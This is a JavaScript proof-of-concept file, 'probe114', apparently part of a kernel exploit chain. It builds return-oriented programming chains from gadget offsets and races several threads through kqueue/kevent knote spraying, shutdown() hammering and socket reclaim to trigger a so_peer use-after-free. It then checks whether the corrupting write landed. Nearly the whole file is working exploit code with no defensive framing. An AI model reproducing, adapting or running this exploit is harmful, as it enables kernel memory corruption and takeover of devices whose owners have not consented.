// probe114 — synchronized wide-window so_peer UAF, ~270 buffering knotes.
//
// Difference from probe110: the reclaim thread does not guess the phase. It
// blocks in kevent(kq0) on the driver S; T1's shutdown(S) enters the peer
// block (captures L) and then runs the sockbuf knote loop, which activates
// kq0's knote and wakes T2 *inside* the window. T2 then closes L and
// reclaims its 0x568 socket slot with socket() while T1 is still walking the
// remaining knotes.
//
// knlist_add uses SLIST_INSERT_HEAD (newest first), so the waiter's kqueue is
// attached LAST, after the 95 buffering knotes, to be walked FIRST.
//
// Signals: val=0xa5 = UAF write landed on the reclaimed socket; val=0 = miss;
// kret = last setup attach return; hret = waiter's kevent return.
const P111_IFINDEX = -1;
const P111_BUF = 270;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const SOCK = b + 0x1bb10;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const sv = m(16);
  write32(sv + 8, 0xffffffff);
  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const scratch = m(8);
  const scratch2 = m(8);
  const kret = m(8);
  const hret = m(8);
  const val = m(4);
  const lenp = m(4);
  write32(lenp, 4);
  const evbuf = m(0x20);
  const ts = m(16);
  write64(ts, 0);
  write64(ts + 8, 1000000);
  const ts2 = m(16);
  write64(ts2, 0);
  write64(ts2 + 8, 4000000);
  const ts3 = m(16);
  write64(ts3, 0);
  write64(ts3 + 8, 2000000);
  const ts4 = m(16);
  write64(ts4, 0);
  write64(ts4 + 8, 10000000);

  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };

  // ---- setup thread: P111_BUF buffering knotes on S ----
  const st0 = m(0xe000);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P111_BUF; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, kret, t.store_rax, t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);
  const pSetup = mkThread(st0, 0x2000);

  // ---- waiter thread: block on kq0, then close L, reclaim, read SO_ERROR ----
  const st2 = m(0x1000);
  const H2 = st2 + 0x800;
  const w2 = [
    t.pop_rax, 363,
    t.pop_rdi, 0, // patched below with kq0 slot
    MOV_EDI,
    t.pop_rsi, 0,
    t.pop_rdx, 0,
    t.pop_rcx, evbuf,
    t.pop_r8, 1,
    t.pop_r9, 0,
    KEVENT,
    t.pop_rdi, hret, t.store_rax,

    t.pop_rax, 6,
    t.pop_rdi, sv + 4, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,

    t.pop_rdi, 2,
    t.pop_rsi, 1,
    t.pop_rdx, 0,
    SOCK,
    t.pop_rdi, scratch2, t.store_rax,

    t.pop_rax, 240,
    t.pop_rdi, ts,
    t.pop_rsi, 0,
    WRAP,

    t.pop_rax, 118,
    t.pop_rdi, scratch2, MOV_EDI,
    t.pop_rsi, 0xffff,
    t.pop_rdx, 0x1007,
    t.pop_rcx, val,
    t.pop_r8, lenp,
    t.pop_r9, 0,
    WRAP,

    t.pop_rdi, 0, THR_EXIT,
  ];
  emit(H2, w2);
  const pWait = mkThread(st2, 0x800);

  // ---- hammer thread: loop shutdown(S) ----
  const st1 = m(0x800);
  const H1 = st1 + 0x400;
  emit(H1, [
    t.pop_rax, 134,
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, 2,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rsp, H1,
  ]);
  const pHammer = mkThread(st1, 0x400);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [P111_IFINDEX, 0x20000024, sv, 12], tag: 'link24' });
  calls.push({ address: THR, args: [pSetup, 0x68], tag: 'thr_setup' });
  sleep(ts2, 'settle_setup');

  // waiter kqueue + attach LAST so it is first in the SLIST walking order
  const kq0s = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq0' });
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, sv, MOV_EDI,
        t.pop_rsi, ch, STORE_EDI,
        t.pop_rdi, kq0s, MOV_EDI,
        t.pop_rdx, 1,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'attach0',
    });
  }

  // patch the waiter chain's kq0 fd slot
  write64(H2 + 3 * 8, kq0s);

  calls.push({ address: THR, args: [pWait, 0x68], tag: 'thr_wait' });
  sleep(ts3, 'settle_wait');
  calls.push({ address: THR, args: [pHammer, 0x68], tag: 'thr_hammer' });
  sleep(ts4, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 16 },
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
    { tag: 'hret', addr: hret, length: 8 },
  ];
  return calls;
}
